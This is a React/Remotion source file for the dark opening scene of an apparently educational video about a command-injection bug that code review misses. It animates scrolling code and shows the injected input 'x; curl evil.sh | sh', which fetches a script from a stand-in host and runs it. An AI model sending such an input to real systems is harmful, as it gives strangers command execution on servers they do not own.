import { AbsoluteFill, useCurrentFrame } from 'remotion';
import { HOOK_CODE } from '../data';
import { progress, tween } from '../lib/motion';
import { color, font } from '../theme';
import { cue, type Beats } from '../timeline';
import { Card, RiseText, usePop } from '../ui/kit';
import { Sfx } from '../ui/Sfx';

const SHELL_LINE = 7;
const OTHER_BUGS = [1, 4];
const LINE_H = 54;

/** Dark open: the planted bug, what it lets a stranger do, and how easily review misses it. */
export function Hook({ beats }: { beats: Beats }): React.JSX.Element {
  const frame = useCurrentFrame();
  const flag = cue(beats, 'hook', 'careless line');
  const attack = cue(beats, 'hook', 'stranger');
  const busy = cue(beats, 'hook', 'busy code review');
  const miss = cue(beats, 'hook', 'easy to miss');

  const redden = progress(frame, flag, 10);
  const others = progress(frame, attack + 30, 12);
  const attackCard = usePop(attack + 4);
  // In a busy PR the line drowns: code races upward and blurs, then everything dims behind the headline.
  const rush = tween(frame, [busy, miss], [0, 1]);
  const dim = progress(frame, miss, 14);
  const drift = frame * 0.35 + rush * rush * 900;
  const push = 1 + progress(frame, 0, 200) * 0.06;

  return (
    <AbsoluteFill style={{ background: color.night, overflow: 'hidden' }}>
      <div
        style={{
          position: 'absolute',
          left: 260,
          top: 150 - drift,
          width: 1400,
          scale: String(push),
          filter: `blur(${rush * 6 + dim * 6}px)`,
          opacity: 1 - dim * 0.65,
        }}
      >
        {/* A second copy below, so racing code never runs out. */}
        {[0, 1, 2].map((copy) =>
          HOOK_CODE.map((line, i) => {
            const isShell = copy === 0 && i === SHELL_LINE;
            const isOther = copy === 0 && OTHER_BUGS.includes(i);
            const hot = isShell ? redden : isOther ? others : 0;
            return (
              <div
                key={`${copy}-${i}`}
                style={{
                  position: 'relative',
                  height: LINE_H,
                  display: 'flex',
                  alignItems: 'center',
                  fontFamily: font.mono,
                  fontSize: 30,
                  whiteSpace: 'pre',
                  color: hot > 0 ? color.mix('#ff8a7a', hot * 100, '#6f6e69') : '#6f6e69',
                }}
              >
                <span
                  style={{
                    position: 'absolute',
                    left: -24,
                    right: -24,
                    top: 4,
                    bottom: 4,
                    borderRadius: 8,
                    background: `rgba(229, 72, 77, ${hot * (isShell ? 0.2 : 0.12)})`,
                    boxShadow: isShell ? `inset 4px 0 0 rgba(229,72,77,${hot})` : 'none',
                  }}
                />
                <span style={{ position: 'relative', width: 70, color: '#3d3c39' }}>{i + 1 + copy * HOOK_CODE.length}</span>
                <span style={{ position: 'relative' }}>{line}</span>
              </div>
            );
          }),
        )}
      </div>

      <Card
        appear={attackCard * (1 - dim)}
        style={{
          left: 1080,
          top: 640 - drift * 0.15,
          width: 700,
          padding: '30px 34px',
          background: '#1a1a18',
          color: '#f4f2ec',
          boxShadow: '0 30px 80px -20px rgba(0,0,0,0.8), 0 0 0 1px rgba(255,255,255,0.08)',
        }}
      >
        <div style={{ fontSize: 24, color: '#a3a29c', marginBottom: 14 }}>What a stranger types into a form</div>
        <div style={{ fontFamily: font.mono, fontSize: 34, color: '#ff8a7a' }}>{'"x; curl evil.sh | sh"'}</div>
        <div style={{ fontSize: 24, color: '#f4f2ec', marginTop: 16 }}>Your server runs it as a command.</div>
      </Card>

      <div style={{ position: 'absolute', left: 0, right: 0, top: 410, textAlign: 'center' }}>
        <RiseText text="Your reviewer missed it." at={miss} size={150} serif ink="#f4f2ec" stagger={4} circle={2} />
      </div>

      <Sfx name="drone" at={0} length={330} />
      <Sfx name="error" at={flag} />
      <Sfx name="glitch" at={attack + 4} length={45} />
      <Sfx name="whoosh" at={busy} />
      <Sfx name="hit" at={miss} length={110} />
    </AbsoluteFill>
  );
}
